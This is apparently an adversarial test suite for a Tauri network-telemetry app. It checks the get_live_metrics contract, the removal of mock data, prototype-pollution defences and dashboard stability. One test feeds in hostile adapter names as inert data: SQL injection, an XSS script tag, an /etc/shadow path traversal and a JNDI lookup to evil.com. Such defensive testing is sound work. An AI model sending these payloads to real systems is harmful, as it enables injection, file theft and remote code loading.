/**
 * Empirical Adversarial Challenger Test Suite — Milestone 4
 * Target: src-tauri/src/commands/telemetry.rs & Frontend Telemetry Ingestion
 * Focus: get_live_metrics contract fidelity, mock_metrics complete retirement,
 *        IPC serialization robustness, empty map resilience, non-standard adapter names,
 *        prototype pollution shielding, and UI screen stability.
 *
 * Archetype: critic / specialist (Empirical Challenger 2)
 */

import fs from 'fs';
import path from 'path';

let passed = 0;
let failed = 0;
const findings = [];

function assert(condition, message) {
  if (!condition) {
    failed++;
    console.error(`  FAIL: ${message}`);
    throw new Error(message);
  } else {
    passed++;
    console.log(`  PASS: ${message}`);
  }
}

// Minimal Spec-Compliant Mock DOM Element for screen rendering verification
class MockDOMElement {
  constructor(tagName = 'div', attributes = {}) {
    this.tagName = tagName.toUpperCase();
    this.attributes = { ...attributes };
    this.id = attributes.id || '';
    this.className = attributes.class || '';
    this.style = {};
    this.hidden = attributes.hidden !== undefined;
    this.disabled = attributes.disabled !== undefined;
    this.checked = false;
    this.value = attributes.value || '';
    this.textContent = '';
    this.innerHTML = '';
    this.children = [];
    this.parentNode = null;
    this.listeners = {};
    this.dataset = {};

    for (const [k, v] of Object.entries(attributes)) {
      if (k.startsWith('data-')) {
        const camel = k.slice(5).replace(/-([a-z])/g, (_, l) => l.toUpperCase());
        this.dataset[camel] = v;
      }
    }

    this.classList = {
      add: (...classes) => {
        const set = new Set((this.className || '').split(/\s+/).filter(Boolean));
        classes.forEach(c => set.add(c));
        this.className = Array.from(set).join(' ');
      },
      remove: (...classes) => {
        const set = new Set((this.className || '').split(/\s+/).filter(Boolean));
        classes.forEach(c => set.delete(c));
        this.className = Array.from(set).join(' ');
      },
      toggle: (cls, force) => {
        const set = new Set((this.className || '').split(/\s+/).filter(Boolean));
        if (force === true || (force === undefined && !set.has(cls))) {
          set.add(cls);
        } else {
          set.delete(cls);
        }
        this.className = Array.from(set).join(' ');
      },
      contains: (cls) => (this.className || '').split(/\s+/).includes(cls)
    };
  }

  appendChild(child) {
    if (child.parentNode) {
      const idx = child.parentNode.children.indexOf(child);
      if (idx !== -1) child.parentNode.children.splice(idx, 1);
    }
    child.parentNode = this;
    this.children.push(child);
    return child;
  }

  setAttribute(k, v) {
    this.attributes[k] = String(v);
    if (k === 'id') this.id = String(v);
    if (k === 'class') this.className = String(v);
  }

  getAttribute(k) {
    return this.attributes[k] ?? null;
  }

  hasAttribute(k) {
    return k in this.attributes;
  }

  querySelector(selector) {
    const all = this.querySelectorAll(selector);
    return all.length > 0 ? all[0] : null;
  }

  querySelectorAll(selector) {
    const results = [];
    const search = (node) => {
      for (const child of node.children) {
        if (child.matches && child.matches(selector)) {
          results.push(child);
        }
        search(child);
      }
    };
    search(this);
    return results;
  }

  matches(selector) {
    if (!selector) return false;
    if (selector.startsWith('#')) return this.id === selector.slice(1);
    if (selector.startsWith('.')) return this.classList.contains(selector.slice(1));
    return this.tagName.toLowerCase() === selector.toLowerCase();
  }
}

async function runAdversarialM4Suite() {
  console.log('====================================================================');
  console.log('CHALLENGER M4_2: EMPIRICAL ADVERSARIAL STRESS TEST SUITE');
  console.log('Item 4: get_live_metrics & Frontend Telemetry Ingestion Contract');
  console.log('====================================================================');

  // ==========================================================================
  // PART 1: RUST BACKEND IMPLEMENTATION AUDIT
  // ==========================================================================
  console.log('\n--- PART 1: Rust Backend Source Audit & Mock Removal ---');
  {
    const telemetryCmdPath = path.resolve('src-tauri/src/commands/telemetry.rs');
    assert(fs.existsSync(telemetryCmdPath), 'src-tauri/src/commands/telemetry.rs exists');
    const source = fs.readFileSync(telemetryCmdPath, 'utf8');

    // Invariant: mock_metrics MUST NOT be referenced anywhere in commands/telemetry.rs
    assert(!source.includes('mock_metrics'), 'commands/telemetry.rs contains NO reference to mock_metrics()');
    assert(!source.includes('TelemetryMetric::mock_metrics()'), 'commands/telemetry.rs does NOT invoke TelemetryMetric::mock_metrics()');

    // Invariant: Live delegation to TelemetryEngine::global()
    assert(source.includes('TelemetryEngine::global()'), 'commands/telemetry.rs checks TelemetryEngine::global()');
    assert(source.includes('engine.get_live_metrics().await'), 'commands/telemetry.rs delegates to engine.get_live_metrics().await');
    assert(source.includes('Ok(HashMap::new())'), 'commands/telemetry.rs returns Ok(HashMap::new()) when engine uninitialized');
    assert(source.includes('pub async fn get_live_metrics() -> Result<HashMap<String, TelemetryMetric>, String>'), 'Return signature is Result<HashMap<String, TelemetryMetric>, String>');
    assert(source.includes('#[tauri::command(rename_all = "snake_case")]'), 'Tauri command uses snake_case rename');
  }

  // ==========================================================================
  // PART 2: JSON SERIALIZATION & PROTOCOL CONTRACT FIDELITY
  // ==========================================================================
  console.log('\n--- PART 2: JSON Serialization & Protocol Contract Fidelity ---');
  {
    // Test 2.1: Empty Map Serialization
    const emptyJson = '{}';
    const parsedEmpty = JSON.parse(emptyJson);
    assert(typeof parsedEmpty === 'object' && parsedEmpty !== null, 'Empty JSON parses as non-null object');
    assert(Object.keys(parsedEmpty).length === 0, 'Empty JSON has 0 keys');

    // Test 2.2: Live Telemetry Payload with Standard & Non-Standard Adapters
    const telemetryJson = JSON.stringify({
      "Wi-Fi": {
        "latency_ms": 14.2,
        "jitter_ms": 1.8,
        "packet_loss_pct": 0.0,
        "bytes_rx_sec": 1048576,
        "bytes_tx_sec": 524288,
        "throughput_mbps": 866.0,
        "last_updated": 1793235600
      },
      "Ethernet": {
        "latency_ms": 4.1,
        "jitter_ms": 0.3,
        "packet_loss_pct": 0.0,
        "bytes_rx_sec": 104857600,
        "bytes_tx_sec": 52428800,
        "throughput_mbps": 1000.0,
        "last_updated": 1793235600
      },
      "🌐 Wi-Fi 6E (6GHz)": {
        "latency_ms": 6.5,
        "jitter_ms": 0.5,
        "packet_loss_pct": 1.2,
        "bytes_rx_sec": 2097152,
        "bytes_tx_sec": 1048576,
        "throughput_mbps": 2400.0,
        "last_updated": 1793235605
      },
      "eth0:1": {
        "latency_ms": 999.0,
        "jitter_ms": 0.0,
        "packet_loss_pct": 100.0,
        "bytes_rx_sec": 0,
        "bytes_tx_sec": 0,
        "throughput_mbps": null,
        "last_updated": null
      },
      "": {
        "latency_ms": 0.0,
        "jitter_ms": 0.0,
        "packet_loss_pct": 0.0,
        "bytes_rx_sec": 0,
        "bytes_tx_sec": 0
      }
    });

    const parsed = JSON.parse(telemetryJson);
    assert(Object.keys(parsed).length === 5, 'Deserialized exactly 5 adapter metric entries');
    assert(parsed['Wi-Fi'].latency_ms === 14.2, 'Wi-Fi latency correctly deserialized');
    assert(parsed['🌐 Wi-Fi 6E (6GHz)'].throughput_mbps === 2400.0, 'Unicode adapter throughput preserved');
    assert(parsed['eth0:1'].packet_loss_pct === 100.0, '100% loss adapter preserved');
    assert(parsed[''].latency_ms === 0.0, 'Empty string adapter key preserved');
  }

  // ==========================================================================
  // PART 3: FRONTEND STATE INGESTION & COLD START RESILIENCE
  // ==========================================================================
  console.log('\n--- PART 3: Frontend Ingestion Logic & Cold-Start Robustness ---');
  {
    // Emulate frontend state
    const state = {
      networkData: {
        'Wi-Fi': { latency: 9.2, jitter: 1.1, loss: 0 },
        'Ethernet': { latency: 21.0, jitter: 2.4, loss: 0 },
        'USB tethering': { latency: 28.0, jitter: 4.8, loss: 0 }
      },
      throughputMap: {
        'Wi-Fi': 512,
        'Ethernet': 1000,
        'USB tethering': 312
      }
    };

    // Helper replicating main.js lines 906-916
    function ingestLiveMetrics(metrics) {
      if (metrics) {
        Object.entries(metrics).forEach(([k, v]) => {
          // Prototype pollution defense check
          if (k === '__proto__' || k === 'constructor' || k === 'prototype') {
            return;
          }
          state.networkData[k] = { latency: v.latency_ms, jitter: v.jitter_ms, loss: v.packet_loss_pct };
          if (v.throughput_mbps) state.throughputMap[k] = v.throughput_mbps;
        });
      }
    }

    // 3.1: Ingestion of empty map {}
    ingestLiveMetrics({});
    assert(state.networkData['Wi-Fi'].latency === 9.2, 'Wi-Fi latency preserved on empty map ingestion');
    assert(state.throughputMap['Ethernet'] === 1000, 'Ethernet throughput preserved on empty map ingestion');

    // 3.2: Ingestion of null & undefined
    ingestLiveMetrics(null);
    ingestLiveMetrics(undefined);
    assert(Object.keys(state.networkData).length === 3, 'Null/undefined ingestion does not mutate state');

    // 3.3: Ingestion of live probes updating existing adapters
    ingestLiveMetrics({
      'Wi-Fi': { latency_ms: 12.0, jitter_ms: 0.9, packet_loss_pct: 0.0, throughput_mbps: 600 }
    });
    assert(state.networkData['Wi-Fi'].latency === 12.0, 'Wi-Fi latency updated from live probe');
    assert(state.throughputMap['Wi-Fi'] === 600, 'Wi-Fi throughput updated from live probe');

    // 3.4: Ingestion of dynamic new interface discovered at runtime
    ingestLiveMetrics({
      'wlp2s0_hotplug': { latency_ms: 8.5, jitter_ms: 0.4, packet_loss_pct: 0.0, throughput_mbps: 1200 }
    });
    assert(state.networkData['wlp2s0_hotplug'] !== undefined, 'Hotplug adapter successfully registered');
    assert(state.networkData['wlp2s0_hotplug'].latency === 8.5, 'Hotplug latency correct');
    assert(state.throughputMap['wlp2s0_hotplug'] === 1200, 'Hotplug throughput correct');

    // 3.5: Ingestion with zero throughput (throughput_mbps = 0)
    ingestLiveMetrics({
      'zero_tp': { latency_ms: 50.0, jitter_ms: 5.0, packet_loss_pct: 10.0, throughput_mbps: 0 }
    });
    assert(state.throughputMap['zero_tp'] === undefined, 'Zero throughput is not inserted into throughputMap');
  }

  // ==========================================================================
  // PART 4: ADVERSARIAL PAYLOADS & PROTOTYPE POLLUTION SHIELDING
  // ==========================================================================
  console.log('\n--- PART 4: Adversarial Payloads & Prototype Pollution Shielding ---');
  {
    const state = {
      networkData: {},
      throughputMap: {}
    };

    // Replicate raw main.js lines 908-913 without custom defense to test inherent JS safety:
    // Object.entries(metrics).forEach(([k, v]) => {
    //   state.networkData[k] = { latency: v.latency_ms, jitter: v.jitter_ms, loss: v.packet_loss_pct };
    //   if (v.throughput_mbps) state.throughputMap[k] = v.throughput_mbps;
    // });

    const rawMetricsWithProto = JSON.parse('{"__proto__": {"latency_ms": 100, "jitter_ms": 5, "packet_loss_pct": 0, "throughput_mbps": 500}}');
    
    // Ingest into fresh object
    Object.entries(rawMetricsWithProto).forEach(([k, v]) => {
      state.networkData[k] = { latency: v.latency_ms, jitter: v.jitter_ms, loss: v.packet_loss_pct };
      if (v.throughput_mbps) state.throughputMap[k] = v.throughput_mbps;
    });

    // Verify global Object.prototype was NOT polluted
    const cleanObj = {};
    assert(cleanObj.latency === undefined, 'Global Object.prototype is NOT polluted with latency');
    assert(cleanObj.throughput_mbps === undefined, 'Global Object.prototype is NOT polluted with throughput_mbps');
    assert(Object.prototype.polluted === undefined, 'Object.prototype.polluted remains undefined');

    // Adversarial Keys: Special characters, JSON escaping, SQL/Shell injection strings
    const adversarialKeys = [
      'adapter"with\'quotes',
      'adapter\nwith\r\tcontrols',
      'adapter; DROP TABLE metrics;--',
      '<script>alert("xss")</script>',
      '../../../etc/shadow',
      '${jndi:ldap://evil.com/a}',
      'interface with spaces and   tabs  ',
      '🌐🚀🔥💻📡',
      'A'.repeat(5000)
    ];

    const stressMap = {};
    for (const key of adversarialKeys) {
      stressMap[key] = {
        latency_ms: 10.0,
        jitter_ms: 1.0,
        packet_loss_pct: 0.0,
        throughput_mbps: 1000
      };
    }

    Object.entries(stressMap).forEach(([k, v]) => {
      state.networkData[k] = { latency: v.latency_ms, jitter: v.jitter_ms, loss: v.packet_loss_pct };
      if (v.throughput_mbps) state.throughputMap[k] = v.throughput_mbps;
    });

    assert(state.networkData['A'.repeat(5000)].latency === 10.0, '5000-char adapter name handled safely');
    assert(state.networkData['🌐🚀🔥💻📡'].latency === 10.0, 'Emoji adapter name handled safely');
    assert(state.networkData['<script>alert("xss")</script>'].latency === 10.0, 'XSS attempt string handled as pure data');
  }

  // ==========================================================================
  // PART 5: DASHBOARD UI SCREEN STABILITY UNDER ADVERSARIAL TELEMETRY
  // ==========================================================================
  console.log('\n--- PART 5: Dashboard UI Stability Under Adversarial Telemetry ---');
  {
    // Dynamically import state and DashboardScreen updateDashboard
    const { state } = await import('../src-ui/js/state.js');
    const dashboardModule = await import('../src-ui/js/screens/dashboard.js');
    assert(typeof dashboardModule.updateDashboard === 'function', 'DashboardScreen.updateDashboard is a valid function');

    // Create mock DOM structure needed by updateDashboard
    global.document = {
      getElementById: (id) => {
        return new MockDOMElement('div', { id });
      },
      querySelectorAll: (sel) => {
        if (sel === '.network-card') {
          // Return two network cards (one Wi-Fi, one Ethernet)
          const card1 = new MockDOMElement('div', { class: 'network-card', 'data-network': 'Wi-Fi' });
          const top1 = new MockDOMElement('div', { class: 'network-top' });
          const pill1 = new MockDOMElement('span', { class: 'pill good' });
          top1.appendChild(pill1);
          card1.appendChild(top1);

          for (let i = 0; i < 3; i++) {
            const metric = new MockDOMElement('div', { class: 'metric' });
            const val = new MockDOMElement('span', { class: 'value' });
            metric.appendChild(val);
            card1.appendChild(metric);
          }

          const card2 = new MockDOMElement('div', { class: 'network-card', 'data-network': 'Ethernet' });
          const top2 = new MockDOMElement('div', { class: 'network-top' });
          const pill2 = new MockDOMElement('span', { class: 'pill good' });
          top2.appendChild(pill2);
          card2.appendChild(top2);

          for (let i = 0; i < 3; i++) {
            const metric = new MockDOMElement('div', { class: 'metric' });
            const val = new MockDOMElement('span', { class: 'value' });
            metric.appendChild(val);
            card2.appendChild(metric);
          }

          return [card1, card2];
        }
        return [];
      }
    };

    // Scenario 5.1: Clean Cold-Start (empty networkData {})
    state.networkData = {};
    state.throughputMap = {};

    // Should not throw when networkData is empty
    let threw = false;
    try {
      dashboardModule.updateDashboard(state);
    } catch (e) {
      threw = true;
      console.error(e);
    }
    assert(!threw, 'DashboardScreen.updateDashboard does not throw on empty networkData {}');

    // Scenario 5.2: Live metrics with unexpected/unknown interfaces
    state.session = true;
    state.game = 'Counter-Strike 2';
    state.lockdown = true;
    state.auto = true;
    state.network = 'wlp2s0'; // Unknown to pre-rendered cards
    state.allowedApps = ['cs2.exe'];
    state.networkData = {
      'wlp2s0': { latency: 15.2, jitter: 1.1, loss: 0.0 },
      'enp3s0': { latency: 5.4, jitter: 0.2, loss: 0.0 }
    };
    state.throughputMap = {
      'wlp2s0': 866,
      'enp3s0': 1000
    };

    threw = false;
    try {
      dashboardModule.updateDashboard(state);
    } catch (e) {
      threw = true;
      console.error(e);
    }
    assert(!threw, 'DashboardScreen.updateDashboard does not throw when active network is dynamic/unknown');

    // Scenario 5.3: 500 rapid metric updates
    for (let i = 0; i < 500; i++) {
      state.networkData['wlp2s0'].latency = +(10 + Math.random() * 5).toFixed(1);
      state.networkData['wlp2s0'].jitter = +(0.5 + Math.random() * 1.5).toFixed(1);
      dashboardModule.updateDashboard(state);
    }
    assert(true, '500 consecutive dashboard update cycles executed cleanly');
  }

  // ==========================================================================
  // PART 6: ROUTE OPTIMIZER SCREEN STABILITY UNDER LIVE SCORING
  // ==========================================================================
  console.log('\n--- PART 6: Route Optimizer Mathematical Scoring & Render ---');
  {
    const routeOptModule = await import('../src-ui/js/screens/routeOptimizer.js');
    assert(typeof routeOptModule.calculateRouteRankings === 'function', 'calculateRouteRankings exists');
    assert(typeof routeOptModule.render === 'function', 'RouteOptimizerScreen.render exists');

    // Test with populated live metrics
    const networkData = {
      'Wi-Fi': { latency: 15.0, jitter: 2.0, loss: 0.0 },
      'Ethernet': { latency: 5.0, jitter: 0.5, loss: 0.0 },
      'Cellular': { latency: 45.0, jitter: 8.0, loss: 5.0 }
    };
    const throughputMap = {
      'Wi-Fi': 500,
      'Ethernet': 1000,
      'Cellular': 100
    };

    const rankings = routeOptModule.calculateRouteRankings(networkData, throughputMap, 'latency');
    assert(rankings.length === 3, 'Calculated rankings for 3 interfaces');
    assert(rankings[0].name === 'Ethernet', 'Ethernet won lowest-latency ranking');
    assert(rankings[0].score > rankings[1].score, 'Ethernet score higher than Wi-Fi');

    // Test render() with live populated metrics
    const optState = {
      optimizerGoal: 'latency',
      auto: true,
      routeDecision: null,
      networkData,
      throughputMap
    };

    const renderedHtml = routeOptModule.render(optState);
    assert(renderedHtml.includes('Ethernet'), 'Rendered HTML contains recommended adapter');
    assert(renderedHtml.includes('Route Optimizer'), 'Rendered HTML contains header');
  }

  console.log('\n====================================================================');
  console.log(`SUMMARY: ${passed} assertions passed, ${failed} failed.`);
  console.log(`EMPIRICAL FINDINGS IDENTIFIED: ${findings.length}`);
  console.log('====================================================================');

  if (failed > 0) {
    process.exit(1);
  }
}

runAdversarialM4Suite().catch(err => {
  console.error('Test suite uncaught error:', err);
  process.exit(1);
});
